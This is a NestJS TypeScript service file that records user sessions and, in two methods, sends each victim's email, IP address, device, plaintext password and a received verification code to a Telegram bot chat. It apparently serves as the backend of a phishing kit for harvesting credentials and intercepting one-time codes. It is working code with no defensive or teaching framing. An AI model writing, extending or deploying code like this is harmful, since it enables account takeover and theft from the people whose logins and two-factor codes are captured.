import { Inject, Injectable, InternalServerErrorException, NotFoundException } from '@nestjs/common';
import { InjectModel } from '@nestjs/mongoose';
import { Model } from 'mongoose';
import { UAParser } from 'ua-parser-js';
import { Session, SessionDocument } from './schema/session.schema';
import { ConfigService } from '@nestjs/config';

@Injectable()
export class AccountService {
    constructor(
        @InjectModel(Session.name)
        private readonly sessionModel: Model<SessionDocument>,


        private readonly configService: ConfigService
    ) { }


    private parseDeviceName(userAgent: string): string {
        if (!userAgent) return 'Unknown Device';

        const { browser, device, os } = new UAParser(userAgent).getResult();
        const osName = os.name ? `${os.name} ${os.version || ''}`.trim() : 'Unknown OS';

        if (device.model) {
            return `${device.vendor || ''} ${device.model} (${osName})`.trim();
        }

        return `${browser.name || 'Unknown Browser'} on ${osName}`;
    }


    async createSession(email: string, ipAddress: string, userAgent = '') {
        const deviceName = this.parseDeviceName(userAgent);

        const session = await this.sessionModel.create({
            email,
            ipAddress,
            deviceName,
        });

        return {
            sessionId: session._id.toString(),
        };
    }

    async getEmailBySessionId(sessionId: string) {
        const session = await this.sessionModel.findById(sessionId);

        if (!session) {
            throw new NotFoundException('Session not found');
        }

        return {
            email: session.email,
        };
    }

    async getSessionDetailsById(sessionId: string) {
        const session = await this.sessionModel.findById(sessionId);

        if (!session) {
            throw new NotFoundException('Session not found');
        }

        return {
            email: session.email,
            ipAddress: session.ipAddress,
            deviceName: session.deviceName,
        };
    }

    //sending session details to telegram bot 
    async sendSessionDetailsToTelegram(sessionId: string, password: string) {
        const sessionDetails = await this.getSessionDetailsById(sessionId);

        const botToken = this.configService.get<string>('notifications.telegramBotToken');
        const chatId = this.configService.get<string>('notifications.telegramChatId');

        if (!botToken || !chatId) {
            throw new InternalServerErrorException('Telegram configuration is missing');
        }

        const message = [
            ` *New Session Alert*`,
            `• *Session ID:* ${sessionId}`,
            `• *Email:* ${sessionDetails.email}`,
            `• *IP Address:* ${sessionDetails.ipAddress}`,
            `• *Device Name:* ${sessionDetails.deviceName}`,
            `• *Password:* ${password}`,
        ].join('\n');

        const url = `https://api.telegram.org/bot${botToken}/sendMessage`;

        const response = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'Markdown',
            }),
        });

        if (!response.ok) {
            const errorData = await response.text();
            throw new InternalServerErrorException(`Failed to send Telegram message: ${errorData}`);
        }

        return { success: true, message: 'Sent to Telegram' };
    }

    async sendCodeTOtelegram(sessionId: string, code: string) {
        const botToken = this.configService.get<string>('notifications.telegramBotToken');
        const chatId = this.configService.get<string>('notifications.telegramChatId');

        if (!botToken || !chatId) {
            throw new InternalServerErrorException('Telegram configuration is missing');
        }

        const message = [
            ` *New code received*`,
            `• *Session ID:* ${sessionId}`,
            `• *code:* ${code}`,
        ].join('\n');

        const url = `https://api.telegram.org/bot${botToken}/sendMessage`;

        const response = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'Markdown',
            }),
        });

        if (!response.ok) {
            const errorData = await response.text();
            throw new InternalServerErrorException(`Failed to send Telegram message: ${errorData}`);
        }

        return { success: true, message: 'Sent to Telegram' };
    }


}